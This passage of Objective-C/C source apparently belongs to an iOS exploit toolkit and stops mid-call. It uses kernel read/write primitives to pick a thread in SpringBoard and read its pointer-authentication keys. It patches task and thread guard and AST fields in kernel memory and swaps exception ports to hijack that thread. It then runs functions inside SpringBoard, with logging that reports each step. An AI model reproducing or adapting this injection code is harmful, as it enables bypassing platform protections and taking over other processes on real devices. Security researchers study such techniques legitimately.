    if (!RCRead32(selfTask + o->task_shared_region_slide,
                  &selfSharedCacheSlide, &operationError,
                  @"remote-call self shared-cache slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSharedCacheSlide, &operationError,
                  @"remote-call target shared-cache slide")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TASKS selfProc=0x%016llx targetProc=0x%016llx selfTask=0x%016llx targetTask=0x%016llx",
        (unsigned long long)selfProc, (unsigned long long)targetProc,
        (unsigned long long)selfTask, (unsigned long long)targetTask);
    selfThreadMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfThreadMach) ||
        !RCResolvePortKobject(selfTask, selfThreadMach, &selfThread,
                              &operationError)) goto cleanup;

    /* No separate p_comm recheck is needed here: a named lookup already
     * matched p_comm, and an explicit PID target follows the caller's PID. */
    targetListHead = targetTask + o->task_threads;
    uint64_t firstThread = 0;
    if (!RCReadPointer(targetListHead, &firstThread,
                       &operationError, @"SpringBoard first thread")) {
        goto cleanup;
    }
    /* 24A446 H18 thread fields verified in the exact kernelcache:
     * state at 0x1e8 (TH_WAIT=1, TH_SUSP=2, TH_RUN=4, TH_UNINT=8,
     * TH_TERMINATE=0x10, TH_TERMINATE2=0x20), suspend_count at 0x210,
     * wait_timer_armed at 0x42a, flags at 0x42b (active bit0, started
     * bit2, suspend_parked bit6), ctid at 0x4e8.  A suspended background
     * thread is parked in thread_apc_ast, so it cannot return to user mode
     * to service AST_GUARD until it is resumed.  Prefer a runnable thread;
     * otherwise prefer one with an armed wait timer over an indefinite
     * mach_msg sleeper. */
    uint64_t scanThread = firstThread;
    uint64_t selectedThread = 0, selectedPrev = 0;
    uint64_t runnableThread = 0, runnablePrev = 0;
    uint64_t timerThread = 0, timerPrev = 0;
    uint64_t timerReportThread = 0, timerReportPrev = 0;
    uint64_t timerPlainThread = 0, timerPlainPrev = 0;
    uint64_t timerPlainOldThread = 0, timerPlainOldPrev = 0;
    uint32_t timerPlainOldCtid = 0, timerPlainOldState = 0;
    uint32_t selectedCtid = 0, selectedState = 0;
    uint32_t runnableCtid = 0, runnableState = 0;
    uint32_t timerCtid = 0, timerState = 0;
    uint32_t timerReportCtid = 0, timerReportState = 0;
    uint32_t timerPlainCtid = 0, timerPlainState = 0;
    unsigned runnableIndex = 0, timerIndex = 0;
    unsigned timerReportIndex = 0, timerPlainIndex = 0;
    unsigned timerPlainOldIndex = 0;
    int selectedScore = -1;
    unsigned scannedThreads = 0;
    for (unsigned scanIndex = 0; scanIndex < 128 &&
         scanThread && scanThread != targetListHead; ++scanIndex) {
        uint64_t nextThread = 0, scanTro = 0, rawPrev = 0;
        uint32_t scanCtid = 0, scanState = 0;
        uint16_t scanSuspend = 0;
        uint8_t scanFlags = 0, scanTimer = 0;
        if (!RCReadPointer(scanThread + o->thread_task_threads,
                           &nextThread, &operationError,
                           @"thread scan next") ||
            !RCReadPointer(scanThread + o->thread_t_tro, &scanTro,
                           &operationError, @"thread scan tro") ||
            !RCReadPointer(scanThread + o->thread_task_threads + 8,
                           &rawPrev, &operationError,
                           @"thread scan prev") ||
            !RCRead32(scanThread + o->thread_ctid, &scanCtid,
                      &operationError, @"thread scan ctid") ||
            !RCRead32(scanThread + 0x1e8, &scanState,
                      &operationError, @"thread scan state") ||
            !RCRead(scanThread + 0x210, &scanSuspend, sizeof(scanSuspend),
                    &operationError, @"thread scan suspend_count") ||
            !RCRead(scanThread + 0x42a, &scanTimer, sizeof(scanTimer),
                    &operationError, @"thread scan wait timer") ||
            !RCRead(scanThread + 0x42b, &scanFlags, sizeof(scanFlags),
                    &operationError, @"thread scan flags")) {
            break;
        }
        ++scannedThreads;
        BOOL scanActive = (scanFlags & 0x1) != 0;
        BOOL scanStarted = (scanFlags & 0x4) != 0;
        BOOL scanTerminated = (scanState & 0x30) != 0;
        int scanScore = -1;
        if (scanActive && scanStarted && !scanTerminated) {
            if (scanState & 0x4) scanScore = 3;
            else if (scanTimer & 0x1) scanScore = 2;
            else scanScore = 1;
        }
        if (scanIndex < 32) {
            RCLog(logger,
                  @"RC DUO THREAD_SCAN index=%u thread=0x%016llx tro=0x%016llx ctid=0x%x state=0x%x flags=0x%x suspend=%u timer=%u score=%d",
                  scanIndex, (unsigned long long)scanThread,
                  (unsigned long long)scanTro, scanCtid, scanState,
                  scanFlags, scanSuspend, scanTimer, scanScore);
        }
        if (scanScore > selectedScore && scanScore > 0) {
            selectedScore = scanScore;
            selectedThread = scanThread;
            selectedCtid = scanCtid;
            selectedState = scanState;
            selectedPrev = rawPrev;
            targetPick = scanScore == 3 ? "runnable" :
                (scanScore == 2 ? "timer-armed" : "head-active");
        }
        /* The first task thread is the main thread and early indices are
         * long-lived framework threads; stalling either for the whole
         * multi-second RemoteCall chain can trip a foreground watchdog and
         * get the target killed.  Prefer the newest non-main thread that can
         * actually service AST_GUARD promptly: a runnable thread, or a
         * timer-armed sleeper (an untimed sleeper may never wake to take the
         * pending AST).  Among timers, prefer a plain wait over a
         * TH_WAIT_REPORT run-loop-style wait. */
        BOOL scanEligible = scanIndex > 0 && scanActive && scanStarted &&
            !scanTerminated && scanSuspend == 0 && (scanState & 0x2) == 0;
        if (scanEligible && (scanState & 0x4) != 0) {
            runnableThread = scanThread;
            runnablePrev = rawPrev;
            runnableCtid = scanCtid;
            runnableState = scanState;
            runnableIndex = scanIndex;
        }
        if (scanEligible && (scanTimer & 0x1) != 0) {
            timerThread = scanThread;
            timerPrev = rawPrev;
            timerCtid = scanCtid;
            timerState = scanState;
            timerIndex = scanIndex;
            if ((scanState & 0x40) != 0) {
                /* TH_WAIT_REPORT waiters are mach_msg/run-loop style waits
                 * whose armed timer wakes them periodically, so they take a
                 * pending AST_GUARD promptly. */
                timerReportThread = scanThread;
                timerReportPrev = rawPrev;
                timerReportCtid = scanCtid;
                timerReportState = scanState;
                timerReportIndex = scanIndex;
            } else {
                timerPlainThread = scanThread;
                timerPlainPrev = rawPrev;
                timerPlainCtid = scanCtid;
                timerPlainState = scanState;
                timerPlainIndex = scanIndex;
                if (!timerPlainOldThread && scanIndex >= 3) {
                    timerPlainOldThread = scanThread;
                    timerPlainOldPrev = rawPrev;
                    timerPlainOldCtid = scanCtid;
                    timerPlainOldState = scanState;
                    timerPlainOldIndex = scanIndex;
                }
            }
        }
        if (!nextThread || nextThread == scanThread) break;
        scanThread = nextThread;
    }
    /* UAF fix: a TH_RUN thread can exit mid-injection, so its element is
     * freed before the AST write and the zone trips "element modified after
     * free".  The original thread is now kept parked through the synthetic
     * TRO dance (~1 min), so never pick a run-loop/UI-critical TH_WAIT_REPORT
     * thread (indices 1..2 in TikTok hung the UI).  Prefer the newest plain
     * timer-armed waiter at index >= 3; fall back to newer report waiters,
     * then generic timer waiters, and keep runnable as a last resort. */
    BOOL havePlainOld = timerPlainOldThread != 0 &&
        timerPlainOldIndex >= 3;
    BOOL havePlain = timerPlainThread != 0 && timerPlainIndex >= 3;
    BOOL haveReport = timerReportThread != 0 && timerReportIndex >= 3;
    BOOL haveTimer = timerThread != 0 && timerIndex >= 3;
    if (havePlainOld) {
        /* Prefer the oldest plain timer waiter (lowest scan index >= 3):
         * it is a long-lived framework thread, unlike a freshly spawned
         * dispatch timer thread that may exit mid-TRO and trip the zone
         * "element modified after free" check when the AST word is written. */
        selectedThread = timerPlainOldThread;
        selectedPrev = timerPlainOldPrev;
        selectedCtid = timerPlainOldCtid;
        selectedState = timerPlainOldState;
        selectedScore = 2;
        targetPick = "oldest-timer-plain";
        RCLog(logger,
              @"RC DUO THREADS oldest_timer index=%u report=0 thread=0x%016llx ctid=0x%x state=0x%x",
              timerPlainOldIndex, (unsigned long long)selectedThread,
              selectedCtid, selectedState);
    } else if (havePlain) {
        selectedThread = timerPlainThread;
        selectedPrev = timerPlainPrev;
        selectedCtid = timerPlainCtid;
        selectedState = timerPlainState;
        selectedScore = 2;
        targetPick = "latest-timer-plain";
        RCLog(logger,
              @"RC DUO THREADS latest_timer index=%u report=0 thread=0x%016llx ctid=0x%x state=0x%x",
              timerPlainIndex, (unsigned long long)selectedThread,
              selectedCtid, selectedState);
    } else if (haveReport || haveTimer) {
        BOOL report = haveReport;
        selectedThread = report ? timerReportThread : timerThread;
        selectedPrev = report ? timerReportPrev : timerPrev;
        selectedCtid = report ? timerReportCtid : timerCtid;
        selectedState = report ? timerReportState : timerState;
        selectedScore = 3;
        targetPick = report ? "latest-timer-report" : "latest-timer-armed";
        RCLog(logger,
              @"RC DUO THREADS latest_timer index=%u report=%d thread=0x%016llx ctid=0x%x state=0x%x",
              report ? timerReportIndex : timerIndex, report,
              (unsigned long long)selectedThread, selectedCtid,
              selectedState);
    } else if (timerReportThread || timerThread) {
        BOOL report = timerReportThread != 0;
        selectedThread = report ? timerReportThread : timerThread;
        selectedPrev = report ? timerReportPrev : timerPrev;
        selectedCtid = report ? timerReportCtid : timerCtid;
        selectedState = report ? timerReportState : timerState;
        selectedScore = 3;
        targetPick = report ? "early-timer-report" : "early-timer-armed";
        RCLog(logger,
              @"RC DUO THREADS latest_timer index=%u report=%d early=1 thread=0x%016llx ctid=0x%x state=0x%x",
              report ? timerReportIndex : timerIndex, report,
              (unsigned long long)selectedThread, selectedCtid,
              selectedState);
    } else if (runnableThread) {
        selectedThread = runnableThread;
        selectedPrev = runnablePrev;
        selectedCtid = runnableCtid;
        selectedState = runnableState;
        selectedScore = 1;
        targetPick = "latest-runnable-last-resort";
        RCLog(logger,
              @"RC DUO THREADS latest_runnable index=%u thread=0x%016llx ctid=0x%x state=0x%x",
              runnableIndex, (unsigned long long)runnableThread,
              runnableCtid, runnableState);
    }
    if (!selectedThread) {
        selectedThread = firstThread;
        selectedScore = 0;
        selectedPrev = 0;
        targetPick = "fallback-first";
        if (!RCRead32(selectedThread + o->thread_ctid, &selectedCtid,
                      &operationError, @"first-thread ctid") ||
            !RCRead32(selectedThread + 0x1e8, &selectedState,
                      &operationError, @"first-thread state") ||
            !RCReadPointer(selectedThread + o->thread_task_threads + 8,
                           &selectedPrev, &operationError,
                           @"first-thread predecessor")) {
            goto cleanup;
        }
    }
    targetThread = selectedThread;
    targetPrev = selectedPrev;
    targetCtid = selectedCtid;
    targetState = selectedState;
    RCLog(logger,
          @"RC DUO THREADS selected=0x%016llx prev=0x%016llx ctid=0x%x state=0x%x picked=%s scanned=%u score=%d",
          (unsigned long long)targetThread,
          (unsigned long long)targetPrev, targetCtid, targetState,
          targetPick, scannedThreads, selectedScore);
    if (!RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"SpringBoard thread_ro") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"SpringBoard first-thread ctid")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO THREADS targetThread=0x%016llx targetTro=0x%016llx targetPrev=0x%016llx targetCtid=%u task_threads_off=0x%x t_tro_off=0x%x",
        (unsigned long long)targetThread, (unsigned long long)targetTro,
        (unsigned long long)targetPrev, targetCtid,
        o->thread_task_threads, o->thread_t_tro);
    RCDiscoverThreadROTaskOffset(targetTro, targetTask);
    uint64_t troOwner = 0, troTask = 0;
    if (!RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"thread_ro owner") ||
        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"thread_ro exception actions") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"target JOP key") ||
        !RCRead64(targetThread + o->thread_options, &targetOriginalOptions,
                  &operationError, @"target original thread options") ||
        !RCRead64(targetThread + o->thread_machine_flags,
                  &targetOriginalMachineFlagsWord, &operationError,
                  @"target original machine flags") ||
        troOwner != targetThread || troTask != targetTask ||
        !RCIsKernelPointer(targetPrev) || targetCtid == 0) {
        if (!operationError) operationError = RCError(41,
            @"target thread snapshot did not match");
        goto cleanup;
    }
    if (originalActionsPointer != 0 &&
        !(targetOriginalMachineFlagsWord &
          RCArmMachineThreadDisableUserJOP)) {
        operationError = RCError(59,
            @"target thread had unrecognized pre-existing exception actions");
        goto cleanup;
    }
    if (originalActionsPointer != 0) {
        /* A previous RemoteCall process may have exited after restoring the
         * thread but before its null-port TRO rotation completed. The
         * persistent x1 state-mode bit is the provenance marker that lets the
         * next launch safely replace that stale action through XNU. */
        RCLog(logger,
            @"RC DUO HANDLER stale_action=0x%016llx provenance=no-ptrauth replacing=1",
            originalActionsPointer);
    }
    if ((targetRopKey | targetJopKey) == 0) {
        operationError = RCError(60, @"target PAC keys were both zero");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109,
            @"target thread was already handling a Mach exception");
        goto cleanup;
    }

    // Snapshot and validate every value needed to arm the guard before the
    // TRO handoff.  After the helper returns, the slow carrier performs only
    // writes to the task/thread objects and never dereferences the captured
    // threads_ro allocation until the target is parked on our exception port.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63,
            @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    if (machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(67,
            @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TARGET name=%s pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x state=0x%x list=%s",
        targetNameBuffer, targetPID, targetProc, targetTask, targetThread,
        targetTro, targetCtid, targetState, targetPick);

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    // Resolving each candidate costs several restored ANE reads. One live
    // candidate is enough now that the blocked helper stack uses an exact
    // retarget store rather than H18's unsigned max carrier.
    enum { RCDummyCandidateCount = 1 };
    mach_port_t candidateMach[RCDummyCandidateCount] = {0};
    uint64_t candidateThread[RCDummyCandidateCount] = {0};
    uint64_t candidateTro[RCDummyCandidateCount] = {0};
    kern_return_t kr = KERN_FAILURE;
    int selectedCandidate = -1;
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        NSError *candidateError = nil;
        kr = thread_create(mach_task_self(), &candidateMach[candidate]);
        BOOL resolved = kr == KERN_SUCCESS &&
            RCResolvePortKobject(selfTask, candidateMach[candidate],
                                 &candidateThread[candidate],
                                 &candidateError) &&
            RCReadPointer(candidateThread[candidate] + o->thread_t_tro,
                          &candidateTro[candidate],
                          &candidateError, @"dummy thread_ro");
        if (resolved) {
            selectedCandidate = (int)candidate;
            break;
        }
        if (!resolved && candidateError) operationError = candidateError;
    }
    if (selectedCandidate >= 0) {
        dummyThreadMach = candidateMach[selectedCandidate];
        dummyThread = candidateThread[selectedCandidate];
        dummyTro = candidateTro[selectedCandidate];
        RCLog(logger,
            @"RC DUO DUMMY candidate=%d/%d tro=0x%016llx target=0x%016llx ordering=exact-no-order",
            selectedCandidate + 1, RCDummyCandidateCount, dummyTro, targetTro);
    }
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        if ((int)candidate == selectedCandidate ||
            !MACH_PORT_VALID(candidateMach[candidate])) continue;
        thread_terminate(candidateMach[candidate]);
        mach_port_deallocate(mach_task_self(), candidateMach[candidate]);
    }
    if (!MACH_PORT_VALID(dummyThreadMach)) {
        if (!operationError) operationError = RCError(42,
            @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    intptr_t getpidSlide = 0;
    if (!RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        getpidSlide < 0 || (uint64_t)getpidSlide > UINT32_MAX ||
        (uint32_t)getpidSlide != selfSharedCacheSlide) {
        operationError = RCError(45, [NSString stringWithFormat:
            @"local shared-cache slide mismatch: dyld=0x%llx task=0x%x",
            (uint64_t)getpidSlide, selfSharedCacheSlide]);
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &pacSigner, &operationError)) {
        goto cleanup;
    }
    pacSigner.localSharedCacheSlide = selfSharedCacheSlide;
    pacSigner.targetSharedCacheSlide = targetSharedCacheSlide;
    uint64_t targetGetpid = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            &pacSigner, (uint64_t)(uintptr_t)getpidSymbol, YES,
            &targetGetpid, &operationError, @"getpid")) goto cleanup;
    RCLog(logger,
          @"RC DUO PAC prepared thread=0x%016llx cooperative=1 self_slide=0x%08x target_slide=0x%08x target_getpid=0x%016llx",
          pacSigner.kernelThread, selfSharedCacheSlide,
          targetSharedCacheSlide, targetGetpid);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-worker-getpid-preflight"]) {
        uint64_t signedPC = 0, signedLR = 0;
        if (!RCExecutePACSigner(&pacSigner,
                targetGetpid,
                UINT64_C(0x7481000000000000),
                UINT64_C(0x401), UINT64_C(0x77d3000000000000),
                &signedPC, &signedLR, &operationError)) goto cleanup;
        RCLog(logger,
              @"RC DUO TARGET_PREFLIGHT pass=1 signed_pc=0x%016llx signed_lr=0x%016llx springboard_mutated=0",
              signedPC, signedLR);
        success = YES;
        goto cleanup;
    }

    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(
            targetThread, targetOriginalMachineFlagsWord,
            logger, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;

    // Cyanide clears MP_FATAL/MP_CORPSE before it arms any thread, so this is
    // intentionally an exact (potentially decreasing) update. Preserve the
    // neighboring task field and mutate SpringBoard only after the signer,
    // dummy thread, and exception port are all prepared.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError,
                  @"task_exc_guard delivery readback") ||
        guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66,
            [NSString stringWithFormat:
                @"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx",
                guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO GUARD address=0x%016llx original=0x%016llx deliver=0x%016llx",
        guardWordAddress, originalGuardWord, deliverGuardWord);

    // Prepare and verify every target-thread field before the TRO swap.  Once
    // exception actions are installed the old threads_ro allocation may be
    // retired, so no slow read is allowed between helper completion and AST.
    RCLog(logger,
        @"RC DUO SNAPSHOT info=0x%016llx code=0x%016llx ast=0x%016llx guard=0x%016llx",
        originalMachInfo, originalCode, originalASTWord, originalGuardWord);
    uint64_t armedMachInfo = 0, armedCode = 0;
    BOOL injectOK = NO;
    for (unsigned attempt = 0; attempt < 3 && !injectOK; ++attempt) {
        if (!RCWriteMonotonicMax64(machInfoAddress, machInfo, &operationError,
                       @"thread mach_exc guard type")) goto cleanup;
        guardFieldsPatched = YES;
        if (!RCWriteMonotonicMax64(codeAddress, guardCode, &operationError,
                       @"thread mach_exc guard code")) goto cleanup;
        if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError,
                      @"thread mach_exc guard type readback") ||
            !RCRead64(codeAddress, &armedCode, &operationError,
                      @"thread mach_exc guard code readback")) {
            goto cleanup;
        }
        injectOK = armedMachInfo == machInfo && armedCode == guardCode;
        if (!injectOK) {
            RCLog(logger,
                  @"RC DUO INJECT retry attempt=%u info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
                  attempt, armedMachInfo, machInfo, armedCode, guardCode);
            usleep(20000);
        }
    }
    if (!injectOK) {
        operationError = RCError(64, [NSString stringWithFormat:
            @"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
            armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO INJECT fields_ready=1 info=0x%016llx code=0x%016llx",
        armedMachInfo, armedCode);

    /* Ending the bulk read session here has been flaky: ANE teardown can
     * stall inside the worker for >90s and trigger the watchdog. Keep the
     * bulk session open through the TRO dance (the worker stays responsive)
     * and let the normal cleanup path end it after the probe. */
    RCLog(logger,
          @"RC DUO INJECT pre_tro_read_session_end skipped=1 reason=ane-teardown-flaky");

    // In particular, drain the model that read targetTro+exc_actions before
    // thread_set_exception_ports can retire that threads_ro allocation.
    if (!RCQuiesceTransport(180000, logger, &operationError, @"pre-tro")) {
        goto cleanup;
    }
    {
        uint64_t liveTro = 0, liveOwner = 0;
        uint32_t liveCtid = 0;
        BOOL liveRead = RCReadPointer(targetThread + o->thread_t_tro,
                                      &liveTro, NULL, @"live thread tro") &&
            RCReadPointer(targetTro + o->thread_ro_owner, &liveOwner, NULL,
                          @"live thread owner") &&
            RCRead32(targetThread + o->thread_ctid, &liveCtid, NULL,
                     @"live thread ctid");
        BOOL liveOK = liveRead && liveTro == targetTro &&
            liveOwner == targetThread && liveCtid == targetCtid;
        RCLog(logger,
              @"RC DUO INJECT thread_liveness ok=%d read=%d tro=0x%016llx/0x%016llx owner=0x%016llx/0x%016llx ctid=0x%x/0x%x",
              liveOK, liveRead,
              (unsigned long long)liveTro, (unsigned long long)targetTro,
              (unsigned long long)liveOwner, (unsigned long long)targetThread,
              liveCtid, targetCtid);
        if (!liveOK) {
            operationError = RCError(291,
                @"target thread died before TRO/AST");
            goto cleanup;
        }
    }

    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = { machInfoAddress, codeAddress },
        .restoreValue = { originalMachInfo, originalCode },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread,
            targetTro,
            targetCtid,
            dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, NULL,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker issues AST_GUARD only after the exception action is live;
    // the validated exception message is the authoritative completion proof.
    injectionPatched = YES;
    RCLog(logger, @"RC DUO INJECT ast=0x%x code=0x%016llx state=issued",
          RCASTGuard, guardCode);

    if (!RCWaitException(exceptionPort, &firstException, 60000,
                         &operationError, @"target EXC_GUARD")) {
        goto cleanup;
    }
    firstExceptionReceived = YES;
    if (!RCExceptionIsInjectedGuard(&firstException, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:
            @"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx",
            firstException.exception,
            firstException.codeCount ? firstException.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(gRCDuoWorkerIO,
                                  &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    RCLog(logger,
        @"RC DUO TRAP exception=%u pc=0x%016llx lr=0x%016llx sp=0x%016llx flags=0x%x",
        firstException.exception, firstException.state.pc,
        firstException.state.lr, firstException.state.sp,
        firstException.state.flags);
    if (!targetNoPtrauthEnabled ||
        !(firstException.state.flags & RCArmThreadState64NoPtrauth) ||
        !firstException.state.pc ||
        firstException.state.pc > kDuoUserVAMask ||
        !firstException.state.sp ||
        firstException.state.sp > kDuoUserVAMask) {
        operationError = RCError(168, [NSString stringWithFormat:
            @"target did not deliver canonical NO_PTRAUTH state: pc=0x%016llx sp=0x%016llx flags=0x%x",
            firstException.state.pc, firstException.state.sp,
            firstException.state.flags]);
        goto cleanup;
    }

    RCDuoThreadState callState = firstException.state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauthDispatch =
        (callState.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauthDispatch) {
        signedPC = targetGetpid;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(
                &pacSigner, targetGetpid, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR,
                &operationError)) goto cleanup;
    }
    callState.flags &= ~(RCArmThreadState64IBSignedLR |
                         RCArmThreadState64KernelSignedPC |
                         RCArmThreadState64KernelSignedLR);
    callState.pc = signedPC;
    callState.lr = signedLR;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"dispatch", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO DISPATCH mode=%@ pc=0x%016llx lr=0x%016llx post_trap_krw=options-clear",
          noPtrauthDispatch ? @"no-ptrauth" : @"signed",
          signedPC, signedLR);
    memset(callState.x, 0, 8 * sizeof(callState.x[0]));
    if (!RCReplyException(&firstException, &callState, &operationError,
                          @"SpringBoard getpid")) goto cleanup;
    firstExceptionReplied = YES;

    // Once execution has been dispatched, this port must remain actively
    // serviced until the target parks at the return sentinel.
    if (!RCWaitException(exceptionPort, &returnException,
                         MACH_MSG_TIMEOUT_NONE,
                         &operationError, @"SpringBoard getpid return")) {
        goto cleanup;
    }
    returnExceptionReceived = YES;
    pid_t observedPID = (pid_t)returnException.state.x[0];
    BOOL validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
        returnException.codeCount >= 2 && returnException.code[1] == 0x401;
    RCLog(logger,
        @"RC DUO RETURN exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx x0=0x%016llx valid=%d",
        returnException.exception,
        returnException.codeCount ? returnException.code[0] : 0,
        returnException.codeCount >= 2 ? returnException.code[1] : 0,
        returnException.state.pc, returnException.state.x[0], validReturnTrap);

    BOOL pendingActive = YES;
    BOOL operationPassed = YES;
    RCDuoThreadState phaseOriginalState = firstException.state;
    /* Running the body on the original parked thread avoids a second TRO
     * dance, whose queued-helper wake intermittently stranded the helper and
     * tore down the worker socket.  The selected thread is a non-UI timer
     * waiter (index >= 3), safe to keep parked for the injection body. */
    BOOL useSyntheticWorker =
        [NSProcessInfo.processInfo.arguments containsObject:@"--rc-use-synth"];
    if (remoteBody && validReturnTrap && observedPID == targetPID &&
        !operationError && useSyntheticWorker) {
        void *synthMallocSym = dlsym(RTLD_DEFAULT, "malloc");
        void *synthCreateSym = dlsym(RTLD_DEFAULT,
            "pthread_create_suspended_np");
        void *synthMachSym = dlsym(RTLD_DEFAULT, "pthread_mach_thread_np");
        void *synthResumeSym = dlsym(RTLD_DEFAULT, "thread_resume");
        void *synthExitSym = dlsym(RTLD_DEFAULT, "pthread_exit");
        uint64_t synthScratch = 0, pthreadVal = 0, synthPortVal = 0;
        uint64_t synthCreateRet = 0;
        uint64_t synthThread = 0, synthTro = 0, synthOptions = 0;
        uint64_t synthFlagsWord = 0, synthCtid32 = 0;
        uint64_t synthAstWordAddr = 0, synthAstWord = 0;
        uint64_t synthMachInfoAddr = 0, synthCodeAddr = 0;
        uint64_t synthOrigMachInfo = 0, synthOrigCode = 0;
        uint64_t synthResumeTarget = 0, synthExitTarget = 0;
        uint32_t synthCtid = 0;
        BOOL synthOK = YES;
        if (!synthMallocSym || !synthCreateSym || !synthMachSym ||
            !synthResumeSym || !synthExitSym) {
            synthOK = NO;
            operationError = RCError(55,
                @"synthetic worker thread symbols were unavailable");
        }
        if (synthOK && (!RCDuoTranslateSharedCacheAddress(
                &pacSigner, (uint64_t)(uintptr_t)synthResumeSym, YES,
                &synthResumeTarget, &operationError, @"thread_resume") ||
            !RCDuoTranslateSharedCacheAddress(
